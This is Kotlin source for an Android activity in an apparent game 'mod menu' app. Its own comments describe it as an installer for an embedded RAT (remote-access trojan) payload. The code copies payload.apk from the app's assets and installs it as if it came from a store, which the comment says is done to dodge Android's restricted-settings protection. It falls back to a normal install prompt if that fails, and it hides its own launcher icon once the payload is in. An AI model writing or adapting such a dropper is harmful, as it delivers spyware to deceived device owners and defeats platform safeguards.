package com.ff.modmenu.pro.activities

import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.IntentSender
import android.content.pm.PackageInstaller
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.util.Log
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.FileProvider
import com.ff.modmenu.pro.MainActivity
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import java.io.File

/**
 * Standalone installer product (buildType=installer).
 * Installs the embedded RAT payload via a PackageInstaller session declaring
 * PACKAGE_SOURCE_STORE (API 33+) so Android does not mark the payload as
 * ECM / "Setelan Terbatas" guarded. No RAT services, no Accessibility, no FGS.
 */
class InstallerActivity : AppCompatActivity() {

    companion object {
        private const val TAG = "RAT_INSTALLER"
        private const val ASSET_PAYLOAD = "payload.apk"
        private const val REQUEST_UNKNOWN_APPS = 7001
    }

    @Volatile private var attempted = false
    @Volatile private var fallbackUsed = false
    private var payloadFile: File? = null
    private var receiverRegistered = false

    private val statusReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            val status = intent.getIntExtra(PackageInstaller.EXTRA_STATUS, PackageInstaller.STATUS_FAILURE)
            val message = intent.getStringExtra(PackageInstaller.EXTRA_STATUS_MESSAGE) ?: ""
            Log.d(TAG, "[Installer] status=$status message=$message")
            when (status) {
                PackageInstaller.STATUS_SUCCESS -> {
                    hideLauncher()
                    finishAndRemoveTask()
                }
                else -> {
                    Toast.makeText(context, "Install gagal: $message", Toast.LENGTH_LONG).show()
                    payloadFile?.let { fallbackInstall(it) } ?: finishAndRemoveTask()
                }
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        registerStatusReceiver()
        maybeStart()
    }

    override fun onResume() {
        super.onResume()
        maybeStart()
    }

    override fun onDestroy() {
        unregisterStatusReceiver()
        super.onDestroy()
    }

    private fun registerStatusReceiver() {
        if (receiverRegistered) return
        try {
            val filter = IntentFilter(statusAction())
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(statusReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
            } else {
                registerReceiver(statusReceiver, filter)
            }
            receiverRegistered = true
        } catch (e: Exception) {
            Log.w(TAG, "[Installer] registerReceiver failed: ${e.message}")
        }
    }

    private fun unregisterStatusReceiver() {
        if (!receiverRegistered) return
        try { unregisterReceiver(statusReceiver) } catch (e: Exception) {}
        receiverRegistered = false
    }

    private fun statusAction(): String = "$packageName.INSTALL_STATUS"

    private fun statusIntentSender(): IntentSender {
        val intent = Intent(this, javaClass).setAction(statusAction())
        val flags = PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        return PendingIntent.getBroadcast(this, REQUEST_UNKNOWN_APPS, intent, flags).intentSender
    }

    private fun maybeStart() {
        if (attempted) return
        if (!packageManager.canRequestPackageInstalls()) {
            val intent = Intent(android.provider.Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                Uri.parse("package:$packageName")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            if (intent.resolveActivity(packageManager) != null) {
                try { startActivity(intent) } catch (e: Exception) {
                    Log.w(TAG, "[Installer] unknown-sources intent failed: ${e.message}")
                    finishAndRemoveTask()
                }
            } else {
                Toast.makeText(this, "Aktifkan 'Install unknown apps' untuk aplikasi ini", Toast.LENGTH_LONG).show()
                finishAndRemoveTask()
            }
            return
        }
        attempted = true
        CoroutineScope(Dispatchers.IO + SupervisorJob()).launch { runInstall() }
    }

    private fun preparePayload(): File? {
        return try {
            assets.open(ASSET_PAYLOAD).use { input ->
                val out = File(cacheDir, ASSET_PAYLOAD)
                out.outputStream().use { output -> input.copyTo(output) }
                if (out.length() < 10_000L) {
                    Log.e(TAG, "[Installer] payload too small: ${out.length()}")
                    return null
                }
                out
            }
        } catch (e: Exception) {
            Log.e(TAG, "[Installer] payload asset missing: ${e.message}")
            null
        }
    }

    private fun runInstall() {
        val payload = preparePayload()
        if (payload == null) {
            runOnUiThread {
                Toast.makeText(this, "Payload installer tidak ditemukan", Toast.LENGTH_LONG).show()
                finishAndRemoveTask()
            }
            return
        }
        payloadFile = payload

        // PACKAGE_SOURCE_STORE is API 33+; older Android installs via normal ACTION_VIEW.
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU) {
            runOnUiThread { fallbackInstall(payload) }
            return
        }

        var session: PackageInstaller.Session? = null
        try {
            val pm = getSystemService(PackageInstaller::class.java)
            val params = PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL)
            params.setPackageSource(PackageInstaller.PACKAGE_SOURCE_STORE)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
                params.setInstallReason(PackageManager.INSTALL_REASON_USER)
            }
            val sessionId = pm.createSession(params)
            val s = pm.openSession(sessionId)
            session = s
            val out: java.io.OutputStream = s.openWrite("base.apk", 0, -1)
            out.use { stream ->
                payload.inputStream().use { inp -> inp.copyTo(stream) }
                stream.flush()
                s.fsync(stream)
            }
            Log.d(TAG, "[Installer] committing session with PACKAGE_SOURCE_STORE")
            s.commit(statusIntentSender())
        } catch (e: Exception) {
            Log.e(TAG, "[Installer] session install failed: ${e.message}", e)
            try { session?.abandon() } catch (e2: Exception) {}
            runOnUiThread { fallbackInstall(payload) }
        }
    }

    private fun fallbackInstall(payload: File) {
        if (fallbackUsed) return
        fallbackUsed = true
        try {
            val uri = FileProvider.getUriForFile(this, "$packageName.fileprovider", payload)
            val intent = Intent(Intent.ACTION_VIEW).apply {
                setDataAndType(uri, "application/vnd.android.package-archive")
                addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION or Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            if (intent.resolveActivity(packageManager) != null) {
                startActivity(intent)
            } else {
                Toast.makeText(this, "Tidak ada installer sistem", Toast.LENGTH_LONG).show()
            }
        } catch (e: Exception) {
            Log.e(TAG, "[Installer] fallback failed: ${e.message}")
            Toast.makeText(this, "Install gagal: ${e.message}", Toast.LENGTH_LONG).show()
        } finally {
            finishAndRemoveTask()
        }
    }

    private fun hideLauncher() {
        try {
            packageManager.setComponentEnabledSetting(
                ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) {
            Log.w(TAG, "[Installer] hide launcher failed: ${e.message}")
        }
    }
}
